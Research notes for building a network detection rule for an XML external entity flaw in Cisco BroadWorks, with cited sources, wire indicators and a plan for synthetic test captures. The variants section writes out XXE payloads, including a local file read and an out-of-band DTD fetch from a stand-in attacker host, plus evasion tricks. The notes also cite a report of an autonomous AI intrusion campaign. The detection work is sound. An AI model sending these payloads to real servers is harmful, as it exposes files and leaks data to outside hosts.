# Research — rule 231, Operation Snowball / CVE-2026-20320

## fetch_intel.py output (cited record)
```
## CVE-2026-20320
Source: https://www.cve.org/CVERecord?id=CVE-2026-20320

**Description:** A vulnerability in the Open Client Interface (OCI) XML Parser of Cisco BroadWorks could allow an unauthenticated, remote attacker to read sensitive configuration information on an affected system. 

 This vulnerability exists because XML entries are improperly parsed due to external entity resolution being allowed by default. An attacker could exploit this vulnerability by sending a crafted XML message to the Open Client Interface &ndash; Provisioning (OCI-P) service. A successful exploit could allow the attacker to view sensitive files from the filesystem with the privileges of the Cisco BroadWorks user.

**Weakness:** Improper Restriction of XML External Entity Reference
**Affected:** Cisco Cisco BroadWorks
**Scores:** cvssV3_1 7.5 CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

**References likely to hold a PoC, lab or pcap:**

**Other references:**
- https://sec.cloudapps.cisco.com/security/center/content/CiscoSecurityAdvisory/cisco-sa-bworks-xxe-uwUd7CEt
```

## Sources
- S1 CVE record / Cisco advisory cisco-sa-bworks-xxe-uwUd7CEt (via fetch_intel.py above): OCI XML parser resolves external entities by default; exploited by "sending a crafted XML message to the OCI-P service"; unauthenticated.
- S2 Malbear Labs, "Operation Snowball: Inside an Autonomous AI Intrusion Campaign", 8 Nov 2026, https://malbearlabs.com/posts/operation-snowball-inside-an-autonomous-ai-intrusion-campaign (copy: Malbear report, section "Target: Cisco BroadWorks Voice Platform"): target XSP Release 23.0.1.1075 "running on port 2208"; "A crafted OCI request to port 2208 causes the XML parser to read arbitrary files"; no payload published.
- S3 Kyberkit, https://kyberkit.com/en/articles/cisco-broadworks-xxe-exploited-cve-2026-20320: "out-of-band blind XXE"; on ADP the affected components are OCS and OCIOverSoap; hunt for "unusual inbound XML messages to the OCI-P interface (port 2208)" and outbound connections from the BroadWorks server; KEV 10 Nov 2026, due 24 Nov 2026.
- S6 lukebeer/broadworks-ocip source, fetched raw: src/BroadworksOCIP/Builder/Builder.php (TCP: `<?xml ...?>` + `<BroadsoftDocument protocol="OCI" xmlns="C" ...>`; SOAP: `<processOCIMessage ...><arg0 ...>` + htmlentities(OCI doc)), Client/Transport/TCPTransport.php (port 2208, newline-terminated replies). SOAP endpoint URL is user-supplied there — the path is NOT confirmed, so the rule does not use it.
- S4 OCI-P wire format: Broadworks::OCIP (https://metacpan.org/pod/Broadworks::OCIP, default port 2208, protocol "OCI"); lukebeer/broadworks-ocip (https://github.com/lukebeer/broadworks-ocip: TCP stream on 2208 or SOAP transport); message root `<BroadsoftDocument protocol="OCI" xmlns="C" ...><sessionId>..</sessionId><command xsi:type="...">` (pyxb-users thread, sourceforge).
- S5 (background knowledge, not fetched) XML 1.0 spec (W3C REC-xml, §2.8 prolog/DTD, §4.2.2 external entities): external entities and external DTD subsets are declared only inside `<!DOCTYPE ...>` via the `SYSTEM` or `PUBLIC` keyword; `<!DOCTYPE` and the keywords are case-sensitive.

## Network-observable indicators
| # | Indicator | Protocol / dir | Field | Value / pattern | Source |
|---|---|---|---|---|---|
| I1 | OCI-P message to provisioning port | TCP client→server | tcp.dest_port | 2208 (cleartext OCI-P) | S2, S4 |
| I2 | Message is OCI-P XML | TCP payload | p_payload | contains `BroadsoftDocument` (optional; attacker may omit) | S4 |
| I3 | DTD in the message | TCP payload | p_payload | contains `<!DOCTYPE` | S1 (crafted XML with external entity), S5 |
| I3a | ASSUMED: legitimate OCI-P never carries a DTD (generated from XSD; broadworks-ocip Builder.php emits none) | — | — | no source states it; main FP risk | S6 (indirect) |
| I4 | External reference | TCP payload | p_payload | `SYSTEM` or `PUBLIC` after the DOCTYPE (external entity, parameter entity, or external DTD subset) | S1, S5 |
| I5 | OCI-over-SOAP variant | HTTP POST client→server | http.uri / body | path unconfirmed (not used); `processOCIMessage` element (S6), OCI doc escaped in body → `&lt;!DOCTYPE` ... `SYSTEM`/`PUBLIC` | S3, S4 |
| I6 | OOB callback (blind XXE) | server→outside | new TCP/DNS from BroadWorks host | out of scope (brief) | S3 |

Not detectable on the wire: file read on the server, key theft, TLS OCI-P (2209) without decryption.

## Variants
- V1 classic external general entity: `<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///...">]>` + `&xxe;` in a field.
- V2 OOB parameter entity (blind, the documented class): `<!DOCTYPE x [<!ENTITY % d SYSTEM "http://attacker/x.dtd"> %d;]>`.
- V3 external DTD subset, no `<!ENTITY` keyword: `<!DOCTYPE BroadsoftDocument SYSTEM "http://attacker/x.dtd">`.
- V4 `PUBLIC` identifier instead of `SYSTEM`; extra whitespace/newlines between tokens.
- V5 OCI-over-SOAP: XXE inside the escaped `processOCIMessage` body (`&lt;!DOCTYPE`).
- V6 UTF-16-encoded document (bytes interleaved with NUL) — evades ASCII substring matching; UNTESTED/limitation unless covered.
- V7 TCP segmentation splitting `<!DOCTYPE` and `SYSTEM` across segments.

## Evidence plan
- Repo: no BroadWorks/OCI/XXE pcap or rule (`grep -il -E "xxe|entity|broadworks|DOCTYPE" rules/` → none; check/pcap list has none).
- Public: no PoC or pcap published (S2/S3 explicitly withhold payloads; fetch_intel lists no PoC refs).
- Lab: BroadWorks is proprietary — no vulnerable container. Generate OCI-P TCP flows with Scapy (full handshake, client→server on 2208, server reply), one pcap per variant V1-V5, V7; payload shape from S4 + S5. Provenance: synthetic.
- Benign: synthetic legitimate OCI-P session on 2208 (AuthenticationRequest, LoginRequest22V5, UserGetRequest22 + responses); synthetic benign SOAP ProvisioningService call; repo `check/pcap/http_1flow_p30.pcap` and `http_mal.pcap` (HTTP with HTML `<!DOCTYPE ... PUBLIC` in responses — tests the HTTP false-positive path).
